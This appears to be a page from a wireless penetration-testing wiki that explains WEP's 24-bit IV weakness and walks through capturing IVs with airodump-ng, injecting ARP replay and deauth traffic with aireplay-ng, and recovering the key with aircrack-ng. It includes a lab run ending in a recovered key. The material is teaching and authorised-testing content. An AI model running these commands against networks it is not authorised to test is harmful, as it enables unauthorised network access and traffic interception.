# Initialization Vectors and IV Collection

Part of the [WEP Cracking Techniques](Readme.md) module. The Initialization Vector (IV) is the 24-bit per-packet value that WEP prepends to the shared key before RC4 encryption, and collecting enough of them is the entire basis of statistical WEP key recovery.

## Overview

WEP encrypts every frame with a keystream derived from a fixed secret key concatenated with a 24-bit IV that changes per packet. The IV is transmitted in cleartext in each frame header so the receiver can reconstruct the same keystream. Because the IV space is tiny and each captured IV leaks a little statistical information about the key, the attacker's job is simply to **capture as many IVs as possible** and feed them to aircrack-ng.

- IV is 24 bits — only ~16.7 million possible values
- IV travels in plaintext, so it is trivially harvested from the air
- The `#Data` column in airodump-ng is effectively an IV counter
- More IVs = higher probability of key recovery

---

## Theory

WEP builds its per-packet keystream like this:

```text
keystream = RC4(IV || WEP_key)
ciphertext = plaintext XOR keystream
```

The IV is 24 bits wide, giving an address space of 2^24 = 16,777,216 values. That is small by cryptographic standards:

- On a busy network the IV counter cycles and **repeats** within hours, causing keystream reuse (see [Keystream-Reuse-Exploitation](Keystream-Reuse-Exploitation.md)).
- Certain IV values are "weak" — they leak key bytes through the RC4 key-scheduling algorithm (the basis of the FMS and KoreK attacks).
- The modern PTW attack extracts statistical information from **every** captured ARP IV, not just weak ones, which is why it needs far fewer packets.

The key insight: WEP's weakness is not brute force of the 24-bit IV itself, but that the collected IVs collectively reveal the static secret key.

| Property | Value |
|---|---|
| IV size | 24 bits |
| IV space | ~16.7 million |
| Transmission | Cleartext (frame header) |
| Reuse threshold | Hours on a busy AP |

---

## How It Works

1. Put the wireless card in monitor mode so it captures all frames on a channel.
2. Lock airodump-ng to the target BSSID and channel and `--write` the capture to disk.
3. Each data frame carries a fresh IV; airodump-ng tallies them in the `#Data` column.
4. Passive collection is slow (you only get an IV per real data packet), so accelerate it by injecting traffic — most effectively an ARP replay that forces the AP to emit new IV-bearing frames.
5. Once enough IVs are on disk, run aircrack-ng against the `.cap` file to recover the key.

> The `#Data` value is what matters, not `#Beacons`. Beacons and management frames do not carry useful IVs.

---

## Commands

Enable monitor mode and find the target:

```bash
airmon-ng start wlan0
airodump-ng wlan0mon
```

Collect IVs, locked to one BSSID and channel, writing to disk:

```bash
airodump-ng --channel <CH> --bssid <BSSID> --write <prefix> wlan0mon
```

| Flag | Meaning |
|---|---|
| `--channel` | Lock to the AP's channel (no hopping) |
| `--bssid` | Filter to the target AP only |
| `--write` | Save capture; produces `<prefix>-01.cap` |
| `--ivs` | Optional: save only IVs, smaller file |

Accelerate collection. First associate, then run an ARP replay:

```bash
aireplay-ng -1 0 -a <BSSID> -h <YOUR_MAC> wlan0mon
aireplay-ng -3 -b <BSSID> -h <YOUR_MAC> wlan0mon
```

Crack once enough IVs are gathered (aircrack-ng can run while collection continues):

```bash
aircrack-ng <prefix>-01.cap
```

---

## Example / Lab Walkthrough

Target `AP 50:D4:F7:47:82:46` on channel 1, attacker MAC `58:A0:23:DD:A3:10`.

```bash
airmon-ng start wlan0
airodump-ng --channel 1 --bssid 50:D4:F7:47:82:46 --write /tmp/wep wlan0mon
```

Watch the `#Data` column climb:

```text
 BSSID              PWR  Beacons  #Data, #/s  CH  ENC  ESSID
 50:D4:F7:47:82:46  -42     1203  184532   412   1  WEP  TargetNet
```

In a second terminal, associate and fire ARP replay to push `#/s` from single digits to hundreds:

```bash
aireplay-ng -1 0 -a 50:D4:F7:47:82:46 -h 58:A0:23:DD:A3:10 wlan0mon
aireplay-ng -3 -b 50:D4:F7:47:82:46 -h 58:A0:23:DD:A3:10 wlan0mon
```

Once `#Data` passes ~40,000 (64-bit) or ~100,000+ (128-bit), recover the key:

```bash
aircrack-ng /tmp/wep-01.cap
```

Successful output:

```text
KEY FOUND! [ 1A:2B:3C:4D:5E ]
Decrypted correctly: 100%
```

---

## How Many IVs Are Needed

The count depends on key length and which attack aircrack-ng uses. The default PTW attack needs dramatically fewer IVs than the older FMS/KoreK statistical attacks.

| Key length | PTW (default `-z`) | FMS / KoreK (`-K`) |
|---|---|---|
| 64-bit (40-bit key) | ~20,000 IVs | ~50,000+ IVs |
| 128-bit (104-bit key) | ~40,000 – 85,000 IVs | ~200,000 – 500,000+ IVs |

> These are probabilistic. If a run fails, keep collecting — aircrack-ng automatically retries as more IVs arrive.

---

## Best Practices

- Always lock airodump-ng to the target channel with `--channel`; channel hopping wastes capture time.
- Use `--bssid` to avoid a cluttered capture file full of irrelevant frames.
- Fake-authenticate before injecting; the AP ignores replay from an unassociated MAC.
- Prefer ARP replay ([ARP-Request-Replay-Attack](../Chop-Chop-and-Packet-Replay-Attacks/ARP-Request-Replay-Attack.md)) as the fastest IV generator.
- Run aircrack-ng against the live `.cap` while collection continues — it re-reads new IVs.
- On a quiet network with no ARP to replay, generate keystream first via [chopchop](../Chop-Chop-and-Packet-Replay-Attacks/Chop-Chop-Attack.md) or [fragmentation](../Chop-Chop-and-Packet-Replay-Attacks/Fragmentation-Attack.md), forge an ARP, then replay it.

---

## Security Considerations

- The 24-bit IV is the structural flaw that makes WEP unsalvageable; it cannot be fixed within the protocol.
- IV collection is passive and undetectable until injection begins — the replay traffic is what a WIDS sees.
- Only capture and inject against networks you are explicitly authorised to test.
- The only real mitigation is protocol replacement: WPA2-AES (CCMP) or WPA3, which use per-packet keys and large nonces that never practically repeat.

---

## Troubleshooting

| Symptom | Likely cause | Fix |
|---|---|---|
| `#Data` barely increases | No client traffic to capture | Start ARP replay or fragmentation |
| ARP replay reports 0 ARP packets | No ARP seen yet | Deauth a client to trigger ARP, or wait |
| aircrack-ng says "not enough IVs" | Below threshold | Keep collecting, then re-run |
| Capture file huge / disk filling | Saving full frames | Use `--ivs` to store only IVs |
| No `#Data` at all | Wrong channel or hopping | Re-lock with `--channel` and `--bssid` |

---

## References

- Aircrack-ng airodump-ng documentation: https://www.aircrack-ng.org/doku.php?id=airodump-ng
- Aircrack-ng cracking WEP tutorial: https://www.aircrack-ng.org/doku.php?id=simple_wep_crack
- Fluhrer, Mantin, Shamir (2001), "Weaknesses in the Key Scheduling Algorithm of RC4"

---

## Related
- [WEP-Cracking](WEP-Cracking.md) — parent WEP attack workflow
- [Keystream-Reuse-Exploitation](Keystream-Reuse-Exploitation.md) — what IV repetition enables
- [Aircrack-ng](Aircrack-ng.md) — consumes collected IVs to recover the key
- [Aireplay-ng](Aireplay-ng.md) — injects traffic to accelerate IV growth
- [ARP-Request-Replay-Attack](../Chop-Chop-and-Packet-Replay-Attacks/ARP-Request-Replay-Attack.md) — fastest way to generate fresh IVs
- [PTW-Attack](../Chop-Chop-and-Packet-Replay-Attacks/PTW-Attack.md) — needs far fewer IVs than FMS/KoreK
- [KoreK-Attack](../Chop-Chop-and-Packet-Replay-Attacks/KoreK-Attack.md) — older statistical attack needing many more IVs
- [WEP-Encryption-Mechanism](../Wireless-Encryption-and-Authentication/WEP-Encryption-Mechanism.md) — how the IV feeds RC4
